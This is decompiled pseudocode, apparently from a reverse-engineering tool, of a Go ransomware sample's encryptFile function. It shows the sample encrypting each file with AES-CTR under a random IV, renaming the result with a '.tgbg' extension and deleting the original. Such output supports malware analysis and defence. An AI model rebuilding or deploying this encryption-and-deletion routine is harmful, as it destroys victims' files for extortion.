
/* WARNING: Unknown calling convention */
/* Name: main.(*EncryptionEngine).encryptFile
   Start: 004da740
   End: 004db240 */

void main___EncryptionEngine__encryptFile
               (main_EncryptionEngine *param_1,undefined8 param_2,undefined8 param_3)

{
  main_KeyManager *pmVar1;
  char extraout_AL;
  int extraout_RAX;
  int iVar2;
  os_File *extraout_RAX_00;
  undefined8 extraout_RAX_01;
  os_File *extraout_RAX_02;
  undefined8 extraout_RAX_03;
  undefined8 extraout_RAX_04;
  undefined8 extraout_RAX_05;
  undefined8 extraout_RAX_06;
  undefined8 uVar3;
  undefined8 extraout_RAX_07;
  uint extraout_RAX_08;
  undefined8 extraout_RAX_09;
  int extraout_RAX_10;
  undefined8 extraout_RAX_11;
  int extraout_RAX_12;
  int extraout_RAX_13;
  int extraout_RCX;
  undefined8 extraout_RCX_00;
  undefined8 extraout_RCX_01;
  int extraout_RCX_02;
  undefined8 extraout_RCX_03;
  undefined8 extraout_RCX_04;
  uint uVar4;
  undefined8 extraout_RBX;
  int extraout_RBX_00;
  undefined8 extraout_RBX_01;
  int extraout_RBX_02;
  int extraout_RBX_03;
  int extraout_RBX_04;
  undefined8 extraout_RBX_05;
  undefined8 extraout_RBX_06;
  undefined8 extraout_RBX_07;
  internal_abi_ITab *extraout_RBX_08;
  int extraout_RBX_09;
  undefined8 extraout_RBX_10;
  undefined8 extraout_RBX_11;
  undefined8 extraout_RBX_12;
  undefined8 extraout_RBX_13;
  undefined8 extraout_RDI;
  int unaff_R14;
  undefined8 in_XMM15_Qa;
  undefined8 in_XMM15_Qb;
  main_EncryptionEngine *pmStack0000000000000008;
  undefined8 uStack0000000000000010;
  undefined8 uStack0000000000000018;
  undefined8 in_stack_fffffffffffffe18;
  undefined8 in_stack_fffffffffffffe20;
  internal_abi_ITab *local_168;
  int local_160;
  int local_158;
  int local_150;
  int local_148;
  undefined8 local_140;
  int local_138;
  undefined8 local_130;
  undefined8 local_128;
  undefined8 local_120;
  internal_abi_ITab *local_118;
  undefined8 uStack_110;
  undefined8 local_108;
  undefined8 local_100;
  os_File *local_f8;
  undefined8 local_f0;
  os_File *local_e8;
  undefined8 local_e0;
  undefined8 local_d8;
  undefined8 local_d0;
  undefined8 local_c8;
  os_File *local_c0;
  undefined8 local_b8;
  runtime__type *local_b0 [2];
  runtime__type *local_a0;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_80;
  undefined8 uStack_78;
  undefined **local_70;
  os_File *poStack_68;
  undefined8 local_60;
  undefined8 uStack_58;
  undefined8 local_50;
  undefined8 uStack_48;
  undefined **local_40;
  os_File *poStack_38;
  undefined8 local_30;
  undefined8 uStack_28;
  code *local_20 [2];
  code **local_10;
  
  pmStack0000000000000008 = param_1;
  uStack0000000000000018 = param_3;
  uStack0000000000000010 = param_2;
                    /* /root/victims/ransom/daf/enc.go:334 */
  while (&local_168 <= *(internal_abi_ITab ***)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:334 */
    runtime_morestack_noctxt();
  }
                    /* /root/victims/ransom/daf/enc.go:337 */
                    /* /root/victims/ransom/daf/enc.go:334 */
                    /* /root/victims/ransom/daf/enc.go:336 */
  os_Stat(uStack0000000000000010,uStack0000000000000018);
                    /* /root/victims/ransom/daf/enc.go:337 */
  if (extraout_RCX != 0) {
                    /* /root/victims/ransom/daf/enc.go:338 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:336 */
                    /* /root/victims/ransom/daf/enc.go:342 */
  local_f0 = extraout_RBX;
  iVar2 = (**(code **)(extraout_RAX + 0x38))(extraout_RBX);
  if (iVar2 == 0) {
                    /* /root/victims/ransom/daf/enc.go:343 */
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:347 */
  iVar2 = (**(code **)(extraout_RAX + 0x38))(local_f0);
  if (0xc80000000 < iVar2) {
                    /* /root/victims/ransom/daf/enc.go:348 */
    uVar3 = (**(code **)(extraout_RAX + 0x38))(local_f0);
    main_formatBytes(uVar3);
    local_130 = extraout_RBX_07;
    local_90 = extraout_RAX_07;
    runtime_convTstring(uStack0000000000000010,uStack0000000000000018);
    local_b0[0] = &datatype_String_string;
    runtime_convTstring(local_90,local_130);
    local_a0 = &datatype_String_string;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
    fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"[!] Skipping large file: %s (%s)\n",0x21,
                local_b0,2,2);
                    /* /root/victims/ransom/daf/enc.go:349 */
    return;
  }
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L370} */
  os_OpenFile(uStack0000000000000010,uStack0000000000000018,0,0);
                    /* /root/victims/ransom/daf/enc.go:354 */
  if (extraout_RBX_00 != 0) {
                    /* /root/victims/ransom/daf/enc.go:355 */
    return;
  }
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L370} */
                    /* /root/victims/ransom/daf/enc.go:357 */
  local_20[0] = main___EncryptionEngine__encryptFile_deferwrap1;
  local_10 = local_20;
  local_e8 = extraout_RAX_00;
                    /* /root/victims/ransom/daf/enc.go:360 */
  runtime_concatstring2(0,uStack0000000000000010,uStack0000000000000018,".tmp",4);
  local_100 = extraout_RAX_01;
                    /* /root/victims/ransom/daf/enc.go:361 */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L380} */
  os_OpenFile(extraout_RAX_01,extraout_RBX_01,0x242,0x1b6);
                    /* /root/victims/ransom/daf/enc.go:362 */
  if (extraout_RBX_02 != 0) {
                    /* /root/victims/ransom/daf/enc.go:363 */
    (**local_10)();
    return;
  }
  local_f8 = extraout_RAX_02;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L380} */
                    /* /root/victims/ransom/daf/enc.go:367 */
  runtime_makeslice(&datatype_Uint8_uint8,0x10,0x10);
  local_88 = extraout_RAX_03;
                    /* /root/victims/ransom/daf/enc.go:368 */
  crypto_rand_Read(extraout_RAX_03,0x10,0x10);
  if (extraout_RBX_03 != 0) {
                    /* /root/victims/ransom/daf/enc.go:369 */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L20} */
    local_158 = extraout_RBX_03;
    local_d0 = extraout_RCX_00;
    if (local_f8 != (os_File *)0x0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L23} */
      os___file__close(local_f8->file);
    }
                    /* /root/victims/ransom/daf/enc.go:370 */
    os_Remove(local_100,extraout_RBX_01);
                    /* /root/victims/ransom/daf/enc.go:371 */
    local_118 = (internal_abi_ITab *)local_158;
    uStack_110 = local_d0;
    (**local_10)();
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:375 */
  os___File__Write(local_f8,local_88,0x10,0x10);
  if (extraout_RBX_04 != 0) {
                    /* /root/victims/ransom/daf/enc.go:376 */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L20} */
    local_160 = extraout_RBX_04;
    local_d8 = extraout_RCX_01;
    if (local_f8 != (os_File *)0x0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L23} */
      os___file__close(local_f8->file);
    }
                    /* /root/victims/ransom/daf/enc.go:377 */
    os_Remove(local_100,extraout_RBX_01);
                    /* /root/victims/ransom/daf/enc.go:378 */
    local_118 = (internal_abi_ITab *)local_160;
    uStack_110 = local_d8;
    (**local_10)();
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:382 */
  pmVar1 = pmStack0000000000000008->keyManager;
  crypto_aes_NewCipher
            ((pmVar1->encryptionKey).__values,(pmVar1->encryptionKey).__count,
             (pmVar1->encryptionKey).__capacity);
                    /* /root/victims/ransom/daf/enc.go:383 */
  if (extraout_RCX_02 != 0) {
                    /* /root/victims/ransom/daf/enc.go:382 */
                    /* /root/victims/ransom/daf/enc.go:384 */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L20} */
    local_150 = extraout_RCX_02;
    local_c8 = extraout_RDI;
    if (local_f8 != (os_File *)0x0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L23} */
      os___file__close(local_f8->file);
    }
                    /* /root/victims/ransom/daf/enc.go:385 */
    os_Remove(local_100,extraout_RBX_01);
                    /* /root/victims/ransom/daf/enc.go:386 */
    local_118 = (internal_abi_ITab *)local_150;
    uStack_110 = local_c8;
    (**local_10)();
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:390 */
  crypto_cipher_NewCTR(extraout_RAX_04,extraout_RBX_05,local_88,0x10,0x10);
                    /* /root/victims/ransom/daf/enc.go:391 */
  local_40 = &go_itab__os_File_io_Writer;
  poStack_38 = local_f8;
  local_50 = extraout_RAX_05;
  uStack_48 = extraout_RBX_06;
  local_30 = in_XMM15_Qa;
  uStack_28 = in_XMM15_Qb;
                    /* /root/victims/ransom/daf/enc.go:394 */
  runtime_makeslice(&datatype_Uint8_uint8,0x100000,0x100000);
  iVar2 = 0;
  local_88 = extraout_RAX_06;
                    /* /root/victims/ransom/daf/enc.go:397 */
  while( true ) {
                    /* /root/victims/ransom/daf/enc.go:442 */
    local_148 = iVar2;
                    /* /root/victims/ransom/daf/enc.go:398 */
    os___File__Read(local_e8,local_88,0x100000,0x100000);
                    /* /root/victims/ransom/daf/enc.go:399 */
    iVar2 = local_148;
    local_168 = extraout_RBX_08;
    local_e0 = extraout_RCX_03;
    if (0 < (int)extraout_RAX_08) {
                    /* /root/victims/ransom/daf/enc.go:400 */
      if (0x100000 < extraout_RAX_08) {
                    /* /root/victims/ransom/daf/enc.go:400 */
                    /* WARNING: Subroutine does not return */
        runtime_panicSliceAcap(in_stack_fffffffffffffe18,in_stack_fffffffffffffe20);
      }
                    /* /root/victims/ransom/daf/enc.go:398 */
                    /* /root/victims/ransom/daf/enc.go:400 */
      local_80 = local_50;
      uStack_78 = uStack_48;
      local_70 = local_40;
      poStack_68 = poStack_38;
      local_60 = local_30;
      uStack_58 = uStack_28;
      crypto_cipher_StreamWriter_Write
                (local_50,uStack_48,local_40,poStack_38,local_30,uStack_28,local_88,extraout_RAX_08,
                 0x100000);
                    /* /root/victims/ransom/daf/enc.go:401 */
      if (extraout_RBX_09 != 0) {
                    /* /root/victims/ransom/daf/enc.go:400 */
                    /* /root/victims/ransom/daf/enc.go:402 */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L20} */
        local_108 = extraout_RCX_04;
        if (local_f8 != (os_File *)0x0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L23} */
          os___file__close(local_f8->file);
        }
                    /* /root/victims/ransom/daf/enc.go:403 */
        os_Remove(local_100,extraout_RBX_01);
                    /* /root/victims/ransom/daf/enc.go:404 */
        uStack_110 = local_108;
        (**local_10)();
        return;
      }
                    /* /root/victims/ransom/daf/enc.go:406 */
                    /* /root/victims/ransom/daf/enc.go:408 */
                    /* /root/victims/ransom/daf/enc.go:442 */
                    /* /root/victims/ransom/daf/enc.go:408 */
      iVar2 = local_148 + extraout_RAX_08;
    }
                    /* /root/victims/ransom/daf/enc.go:442 */
                    /* /root/victims/ransom/daf/enc.go:408 */
    if ((io_EOF.tab == local_168) &&
       (local_138 = iVar2, runtime_ifaceeq(local_168,local_e0,io_EOF.data), iVar2 = local_138,
       extraout_AL != '\0')) break;
    if (local_168 != (internal_abi_ITab *)0x0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L20} */
      if (local_f8 != (os_File *)0x0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L23} */
        os___file__close(local_f8->file);
      }
                    /* /root/victims/ransom/daf/enc.go:413 */
      os_Remove(local_100,extraout_RBX_01);
                    /* /root/victims/ransom/daf/enc.go:414 */
      local_118 = local_168;
      uStack_110 = local_e0;
      (**local_10)();
      return;
    }
  }
                    /* /root/victims/ransom/daf/enc.go:419 */
  local_80 = local_50;
  uStack_78 = uStack_48;
  local_70 = local_40;
  poStack_68 = poStack_38;
  local_60 = local_30;
  uStack_58 = uStack_28;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/crypto/cipher/io.go#L49}
                        */
  iVar2 = 0;
  if (local_40 != (undefined **)0x0) {
    uVar4 = (uint)*(dword *)(local_40 + 2);
    do {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/crypto/cipher/io.go#L49}
                        */
      iVar2 = (uVar4 & *(uint *)main__typeAssert_0) * 0x10;
      if (*(undefined **)(main__typeAssert_0 + iVar2 + 8) == local_40[1]) {
        iVar2 = *(int *)(main__typeAssert_0 + iVar2 + 0x10);
        goto LAB_004daf47;
      }
      uVar4 = uVar4 + 1;
    } while (*(undefined **)(main__typeAssert_0 + iVar2 + 8) != (undefined *)0x0);
    local_c0 = poStack_38;
    runtime_typeAssert(&main__typeAssert_0,local_40[1]);
    iVar2 = extraout_RAX_13;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/crypto/cipher/io.go#L50}
                        */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/crypto/cipher/io.go#L49}
                        */
  }
LAB_004daf47:
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/crypto/cipher/io.go#L49}
                        */
  if (iVar2 != 0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/crypto/cipher/io.go#L50}
                        */
    (**(code **)(iVar2 + 0x18))();
  }
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L20} */
  if (local_f8 != (os_File *)0x0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L23} */
    os___file__close(local_f8->file);
  }
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L20} */
  if (local_e8 != (os_File *)0x0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file_posix.go#L23} */
    os___file__close(local_e8->file);
  }
                    /* /root/victims/ransom/daf/enc.go:424 */
  runtime_concatstring2(0,uStack0000000000000010,uStack0000000000000018,".bak",4);
  local_140 = extraout_RBX_10;
  local_b8 = extraout_RAX_09;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L421} */
  os_rename(uStack0000000000000010,uStack0000000000000018,extraout_RAX_09,extraout_RBX_10);
                    /* /root/victims/ransom/daf/enc.go:425 */
  if (extraout_RAX_10 != 0) {
    local_120 = extraout_RBX_11;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L421} */
                    /* /root/victims/ransom/daf/enc.go:426 */
    os_Remove(local_100,extraout_RBX_01);
                    /* /root/victims/ransom/daf/enc.go:427 */
    uStack_110 = local_120;
    (**local_10)();
    return;
  }
                    /* /root/victims/ransom/daf/enc.go:431 */
  runtime_concatstring2(0,uStack0000000000000010,uStack0000000000000018,".tgbg",5);
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L421} */
  os_rename(local_100,extraout_RBX_01,extraout_RAX_11,extraout_RBX_12);
                    /* /root/victims/ransom/daf/enc.go:432 */
  if (extraout_RAX_12 == 0) {
                    /* /root/victims/ransom/daf/enc.go:440 */
    os_Remove(local_b8,local_140);
                    /* /root/victims/ransom/daf/enc.go:442 */
    main___EncryptionEngine__recordSuccess(pmStack0000000000000008,local_138);
                    /* /root/victims/ransom/daf/enc.go:443 */
    (**local_10)();
    return;
  }
  local_128 = extraout_RBX_13;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L421} */
                    /* /root/victims/ransom/daf/enc.go:434 */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/os/file.go#L421} */
  os_rename(local_b8,local_140,uStack0000000000000010,uStack0000000000000018);
                    /* /root/victims/ransom/daf/enc.go:435 */
  os_Remove(local_100,extraout_RBX_01);
                    /* /root/victims/ransom/daf/enc.go:436 */
  uStack_110 = local_128;
  (**local_10)();
  return;
}

